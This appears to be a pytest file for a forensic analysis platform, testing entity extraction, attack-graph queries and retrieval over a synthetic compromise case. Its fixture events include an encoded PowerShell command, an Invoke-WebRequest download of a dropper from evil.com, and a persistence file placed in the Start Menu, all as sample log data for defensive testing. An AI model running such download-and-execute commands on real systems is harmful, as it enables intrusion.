"""Phase 2 end-to-end verification tests (Modules 1-8 + CASE-2026-001).

Tests:
  - Entity extraction (USER, HOST, PROCESS, FILE, IP_ADDRESS, DOMAIN, EVENT, SESSION, HASH)
  - Relationship extraction (logged_into, executed, spawned, created, connected_to, downloaded, modified) + provenance
  - Knowledge Graph abstraction (create_entity, create_relationship, find_entity, find_neighbors, find_path, find_attack_path, find_events_associated_with_entity)
  - Neo4j fallback abstraction when Neo4j is not running
  - Vector indexing & retrieval (FAISSVectorStore, VectorRetriever, SentenceTransformerEmbeddings)
  - Graph queries & GraphRetriever (HOST-01, USER-A, PowerShell, PROCESS-X, USER->IP, surrounding events)
  - Hybrid retrieval & GraphRAG Context Builder ("How did HOST-01 become compromised?")
  - CASE-2026-001 full attack chain:
      User -> Host -> Word -> PowerShell -> Encoded Command -> External IP -> File
  - New API endpoints: /entities, /entities/{id}, /relationships, /graph/paths, /retrieval/context
"""
import hashlib
import io
import json

import pytest

from app.api.vector_index import get_embedder
from app.core.config import Settings
from app.database import SessionLocal
from app.graph import (
    SQLAlchemyGraphBackend,
    create_entity,
    create_relationship,
    find_attack_path,
    find_entity,
    find_events_associated_with_entity,
    find_events_for_host,
    find_events_surrounding_process,
    find_neighbors,
    find_network_connections_for_process,
    find_path,
    find_paths_between_entities,
    find_processes_executed_by_user,
    find_processes_spawned_by,
    get_graph_backend,
)
from app.main import app
from app.models.entity import Entity
from app.models.forensic_event import ForensicEvent
from app.models.relationship import Relationship
from app.services.embedding_service import EmbeddingService
from app.services.retrieval.embeddings import SentenceTransformerEmbeddings
from app.services.retrieval.graph_retriever import GraphRetriever
from app.services.retrieval.graphrag_context import GraphRAGContextBuilder
from app.services.retrieval.hybrid_retriever import HybridRetriever
from app.services.retrieval.vector_retriever import VectorRetriever
from app.services.retrieval.vector_store import FAISSVectorStore
from tests.test_retrieval_api import HashingEmbedder

CASE_2026_001_EVENTS = [
    {
        "id": "case-evt-01",
        "timestamp": "2026-03-10T08:00:00Z",
        "event_type": "login_success",
        "host": "HOST-01",
        "user": "USER-A",
        "source_ip": "10.10.1.15",
        "session_id": "S-9001",
    },
    {
        "id": "case-evt-02",
        "timestamp": "2026-03-10T08:02:00Z",
        "event_type": "process_creation",
        "host": "HOST-01",
        "user": "USER-A",
        "process_name": "winword.exe",
        "parent_process": "explorer.exe",
        "file_path": "C:\\Users\\USER-A\\Documents\\invoice.docx",
    },
    {
        "id": "case-evt-03",
        "timestamp": "2026-03-10T08:03:00Z",
        "event_type": "process_creation",
        "host": "HOST-01",
        "user": "USER-A",
        "process_name": "powershell.exe",
        "parent_process": "winword.exe",
        "command_line": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        "destination_ip": "198.51.100.77",
        "file_path": "C:\\Users\\USER-A\\AppData\\Local\\Temp\\stage2.exe",
    },
    {
        "id": "case-evt-04",
        "timestamp": "2026-03-10T08:03:30Z",
        "event_type": "file_download",
        "host": "HOST-01",
        "user": "USER-A",
        "process_name": "powershell.exe",
        "command_line": "powershell.exe Invoke-WebRequest http://evil.com/dropper.ps1 -OutFile C:\\Users\\USER-A\\AppData\\Local\\Temp\\dropper.ps1",
        "destination_ip": "198.51.100.77",
        "file_path": "C:\\Users\\USER-A\\AppData\\Local\\Temp\\dropper.ps1",
    },
    {
        "id": "case-evt-05",
        "timestamp": "2026-03-10T08:04:00Z",
        "event_type": "file_modified",
        "host": "HOST-01",
        "user": "USER-A",
        "process_name": "powershell.exe",
        "source_file_path": "C:\\Users\\USER-A\\AppData\\Local\\Temp\\dropper.ps1",
        "file_path": "C:\\Users\\USER-A\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\persist.ps1",
    },
    {
        "id": "case-evt-06",
        "timestamp": "2026-03-10T08:05:00Z",
        "event_type": "process_creation",
        "host": "HOST-01",
        "user": "USER-A",
        "process_name": "cmd.exe",
        "parent_process": "powershell.exe",
        "command_line": "cmd.exe /c whoami",
        "destination_ip": "203.0.113.88",
    },
]
CASE_BYTES = json.dumps(CASE_2026_001_EVENTS).encode()


@pytest.fixture()
def db():
    s = SessionLocal()
    try:
        yield s
    finally:
        s.close()


@pytest.fixture()
def case_2026_001(client, make_user, login):
    user = make_user()
    headers = login(user.email)
    inv = client.post(
        "/api/investigations",
        json={"case_id": "CASE-2026-001", "case_name": "HOST-01 Compromise", "host": "HOST-01"},
        headers=headers,
    )
    assert inv.status_code == 201, inv.text
    inv_id = inv.json()["id"]

    up = client.post(
        f"/api/investigations/{inv_id}/evidence/upload",
        files={"file": ("case_2026_001.json", io.BytesIO(CASE_BYTES), "application/json")},
        headers=headers,
    )
    assert up.status_code == 200, up.text
    assert up.json()["events_created"] == len(CASE_2026_001_EVENTS)

    app.dependency_overrides[get_embedder] = lambda: HashingEmbedder("test-hash-embedder")
    try:
        b = client.post(f"/api/investigations/{inv_id}/vector-index/build", headers=headers)
        assert b.status_code == 200, b.text
        yield client, headers, user.id, inv_id
    finally:
        app.dependency_overrides.pop(get_embedder, None)


def test_entity_and_relationship_extraction_and_provenance(db, case_2026_001):
    client, headers, _uid, inv_id = case_2026_001
    entities = db.query(Entity).filter_by(investigation_id=inv_id).all()
    by_type_name = {(e.entity_type, e.name): e for e in entities}

    # Module 1 entity types all extracted deterministically
    assert ("user", "USER-A") in by_type_name
    assert ("host", "HOST-01") in by_type_name
    assert ("process", "winword.exe") in by_type_name
    assert ("process", "powershell.exe") in by_type_name
    assert ("process", "cmd.exe") in by_type_name
    assert ("ip", "198.51.100.77") in by_type_name
    assert ("domain", "evil.com") in by_type_name  # 2-label domain extracted, filenames ignored
    assert ("session", "S-9001") in by_type_name
    assert ("event", "Encoded Command") in by_type_name
    assert ("file", "C:\\Users\\USER-A\\AppData\\Local\\Temp\\stage2.exe") in by_type_name

    # Entity metadata: first_seen, last_seen, risk information, source events
    ps = by_type_name[("process", "powershell.exe")]
    assert ps.first_seen is not None and ps.last_seen is not None
    assert ps.risk_score >= 70
    assert ps.max_severity == "critical"
    assert ps.event_count >= 3
    assert len(ps.source_event_ids) >= 3

    # Module 2 relationships + provenance
    rels = db.query(Relationship).filter_by(investigation_id=inv_id).all()
    rel_triples = {
        (
            db.get(Entity, r.source_entity_id).name,
            r.relationship_type,
            db.get(Entity, r.target_entity_id).name,
        ): r
        for r in rels
    }

    assert ("USER-A", "logged_into", "HOST-01") in rel_triples
    assert ("HOST-01", "executed", "winword.exe") in rel_triples
    assert ("winword.exe", "spawned", "powershell.exe") in rel_triples
    assert ("powershell.exe", "executed", "Encoded Command") in rel_triples
    assert ("Encoded Command", "connected_to", "198.51.100.77") in rel_triples
    assert ("powershell.exe", "connected_to", "198.51.100.77") in rel_triples
    assert ("HOST-01", "connected_to", "198.51.100.77") in rel_triples
    assert ("powershell.exe", "downloaded", "C:\\Users\\USER-A\\AppData\\Local\\Temp\\dropper.ps1") in rel_triples
    assert (
        "C:\\Users\\USER-A\\AppData\\Local\\Temp\\dropper.ps1",
        "modified",
        "C:\\Users\\USER-A\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\persist.ps1",
    ) in rel_triples
    assert ("powershell.exe", "created", "C:\\Users\\USER-A\\AppData\\Local\\Temp\\stage2.exe") in rel_triples

    for r in rels:
        assert r.source_event_id is not None
        assert r.timestamp is not None
        assert 0.0 < r.confidence <= 1.0
        assert r.source == "case_2026_001.json"


def test_case_2026_001_expected_attack_graph_chain(db, case_2026_001):
    """Verify expected graph chain:
    User -> Host -> Word -> PowerShell -> Encoded Command -> External IP -> File
    """
    client, headers, _uid, inv_id = case_2026_001

    user_e = find_entity(db, inv_id, entity_type="USER", name="USER-A")
    host_e = find_entity(db, inv_id, entity_type="HOST", name="HOST-01")
    word_e = find_entity(db, inv_id, entity_type="PROCESS", name="winword.exe")
    ps_e = find_entity(db, inv_id, entity_type="PROCESS", name="powershell.exe")
    enc_e = find_entity(db, inv_id, entity_type="EVENT", name="Encoded Command")
    ip_e = find_entity(db, inv_id, entity_type="IP_ADDRESS", name="198.51.100.77")
    file_e = find_entity(db, inv_id, entity_type="FILE", name="C:\\Users\\USER-A\\AppData\\Local\\Temp\\stage2.exe")
    assert all(x is not None for x in (user_e, host_e, word_e, ps_e, enc_e, ip_e, file_e))

    # Verify the exact directed edges along the chain
    rels = db.query(Relationship).filter_by(investigation_id=inv_id).all()
    edge_set = {(r.source_entity_id, r.relationship_type, r.target_entity_id) for r in rels}
    assert (user_e.id, "logged_into", host_e.id) in edge_set
    assert (host_e.id, "executed", word_e.id) in edge_set
    assert (word_e.id, "spawned", ps_e.id) in edge_set
    assert (ps_e.id, "executed", enc_e.id) in edge_set
    assert (enc_e.id, "connected_to", ip_e.id) in edge_set
    assert (enc_e.id, "created", file_e.id) in edge_set

    # Attack path finder discovers the multi-hop compromise chain
    attack_paths = find_attack_path(db, inv_id, start_entity_id=user_e.id)
    assert attack_paths
    all_node_names = {n.name for p in attack_paths for n in p.nodes}
    assert {"USER-A", "HOST-01", "winword.exe", "powershell.exe", "Encoded Command", "198.51.100.77"} <= all_node_names

    # Path API returns non-empty attack paths
    paths_resp = client.get(f"/api/investigations/{inv_id}/graph/paths", headers=headers)
    assert paths_resp.status_code == 200
    assert len(paths_resp.json()) > 0


def test_knowledge_graph_abstraction_and_queries(db, case_2026_001):
    _client, _headers, uid, inv_id = case_2026_001

    # Fallback works cleanly when Neo4j is not running
    backend = get_graph_backend(Settings(_env_file=None, environment="test", graph_backend="auto"))
    assert isinstance(backend, SQLAlchemyGraphBackend)

    # create_entity / create_relationship / find_entity / find_neighbors / find_path / find_events_associated_with_entity
    custom_ent = create_entity(db, inv_id, "DOMAIN", "c2-backup.evil.com")
    ps_ent = find_entity(db, inv_id, entity_type="PROCESS", name="powershell.exe")
    assert custom_ent is not None and ps_ent is not None
    custom_rel = create_relationship(
        db, inv_id, ps_ent, custom_ent, "connected_to", confidence=0.8, source_name="unit_test"
    )
    assert custom_rel is not None
    db.flush()

    neighbors = find_neighbors(db, inv_id, ps_ent.id, direction="both", max_depth=1)
    assert any(h.entity.id == custom_ent.id for h in neighbors)

    paths = find_path(db, inv_id, find_entity(db, inv_id, name="USER-A").id, find_entity(db, inv_id, name="198.51.100.77").id)
    assert paths and len(paths[0].steps) >= 2

    host_events = find_events_associated_with_entity(db, inv_id, find_entity(db, inv_id, name="HOST-01").id)
    assert len(host_events) == len(CASE_2026_001_EVENTS)

    # Module 6 GraphRetriever & queries
    gr = GraphRetriever()
    assert len(gr.find_events_related_to(db, inv_id, "HOST-01", requester_id=uid)) == len(CASE_2026_001_EVENTS)
    user_procs = gr.find_processes_executed_by(db, inv_id, "USER-A", requester_id=uid)
    assert {"winword.exe", "powershell.exe", "cmd.exe"} <= {p.name for p in user_procs}
    spawned = gr.find_processes_spawned_by(db, inv_id, "powershell.exe", requester_id=uid)
    assert "cmd.exe" in {p.name for p in spawned}
    conns = gr.find_network_connections_for_process(db, inv_id, "powershell.exe", requester_id=uid)
    assert "198.51.100.77" in {ent.name for ent, _rel, _ev in conns}
    user_ip_paths = gr.find_paths_between(db, inv_id, "USER-A", "198.51.100.77", requester_id=uid)
    assert user_ip_paths
    surrounding = gr.find_events_surrounding_process(db, inv_id, "powershell.exe", requester_id=uid, window_minutes=5)
    assert len(surrounding) == len(CASE_2026_001_EVENTS)


def test_vector_store_and_sentence_transformer_interface(db, case_2026_001, tiny_model_dir):
    _client, _headers, uid, inv_id = case_2026_001

    # Real local SentenceTransformerEmbeddings interface
    emb = SentenceTransformerEmbeddings(model_name=tiny_model_dir, device="cpu", batch_size=4)
    assert isinstance(emb, EmbeddingService)

    store = FAISSVectorStore()
    vr = VectorRetriever(vector_store=store)
    op = vr.index_evidence(db, inv_id, emb, rebuild=True)
    assert op.embedded > 0

    hits = vr.retrieve_top_k_evidence(
        db,
        inv_id,
        "powershell encoded command contacting 198.51.100.77",
        requester_id=uid,
        embedder=emb,
        top_k=5,
        min_score=0.0,
    )
    assert hits and hits[0].provenance.evidence_sha256 == hashlib.sha256(CASE_BYTES).hexdigest()


def test_hybrid_and_graphrag_context_and_new_apis(db, case_2026_001, make_user, login):
    client, headers, uid, inv_id = case_2026_001
    embedder = HashingEmbedder("test-hash-embedder")

    # Module 7 + 8 via Python service
    builder = GraphRAGContextBuilder(HybridRetriever())
    ctx = builder.build(
        db,
        inv_id,
        "How did HOST-01 become compromised?",
        requester_id=uid,
        embedder=embedder,
        top_k=10,
        min_score=0.0,
    )
    assert ctx.query == "How did HOST-01 become compromised?"
    assert ctx.grounded is True
    assert ctx.evidence
    assert ctx.entities
    assert ctx.relationships
    assert ctx.timeline
    assert [e.timestamp for e in ctx.timeline if e.timestamp] == sorted(
        e.timestamp for e in ctx.timeline if e.timestamp
    )
    assert ctx.attack_paths
    assert ctx.provenance
    assert ctx.source_ids["event_ids"]
    assert ctx.source_ids["evidence_ids"]

    # Module 8 API: POST /api/investigations/{id}/retrieval/context
    app.dependency_overrides[get_embedder] = lambda: embedder
    try:
        resp = client.post(
            f"/api/investigations/{inv_id}/retrieval/context",
            json={"query": "How did HOST-01 become compromised?", "top_k": 10, "min_score": 0.0},
            headers=headers,
        )
        assert resp.status_code == 200, resp.text
        body = resp.json()
        assert body["query"] == "How did HOST-01 become compromised?"
        assert body["grounded"] is True
        assert body["evidence"] and body["entities"] and body["relationships"] and body["timeline"] and body["attack_paths"] and body["provenance"]
    finally:
        app.dependency_overrides.pop(get_embedder, None)

    # New Entity Explorer & Evidence Relationship View APIs
    ent_list = client.get(f"/api/investigations/{inv_id}/entities", headers=headers)
    assert ent_list.status_code == 200
    assert len(ent_list.json()) >= 8
    ps_item = next(e for e in ent_list.json() if e["name"] == "powershell.exe")

    ent_detail = client.get(f"/api/investigations/{inv_id}/entities/{ps_item['id']}", headers=headers)
    assert ent_detail.status_code == 200
    detail_json = ent_detail.json()
    assert detail_json["entity"]["name"] == "powershell.exe"
    assert detail_json["related_events"]
    assert detail_json["relationships"]
    assert detail_json["provenance_files"] == ["case_2026_001.json"]

    rel_list = client.get(f"/api/investigations/{inv_id}/relationships", headers=headers)
    assert rel_list.status_code == 200
    assert any(r["relationship_type"] == "spawned" for r in rel_list.json())
    assert all(r["source_event_id"] and r["confidence"] > 0 for r in rel_list.json())

    # Graph endpoint includes enriched node risk & edge provenance
    graph_resp = client.get(f"/api/investigations/{inv_id}/graph", headers=headers)
    assert graph_resp.status_code == 200
    g = graph_resp.json()
    assert g["nodes"] and g["edges"]
    assert any(n["risk_score"] > 0 and n["source_event_ids"] for n in g["nodes"])
    assert all(e["event_id"] and e["timestamp"] and e["provenance_source"] == "case_2026_001.json" for e in g["edges"])

    # Ownership isolation on all new endpoints
    other = make_user()
    other_headers = login(other.email)
    assert client.get(f"/api/investigations/{inv_id}/entities", headers=other_headers).status_code == 404
    assert client.get(f"/api/investigations/{inv_id}/entities/{ps_item['id']}", headers=other_headers).status_code == 404
    assert client.get(f"/api/investigations/{inv_id}/relationships", headers=other_headers).status_code == 404
    assert client.get(f"/api/investigations/{inv_id}/graph/paths", headers=other_headers).status_code == 404
    assert client.post(
        f"/api/investigations/{inv_id}/retrieval/context",
        json={"query": "HOST-01"},
        headers=other_headers,
    ).status_code == 403
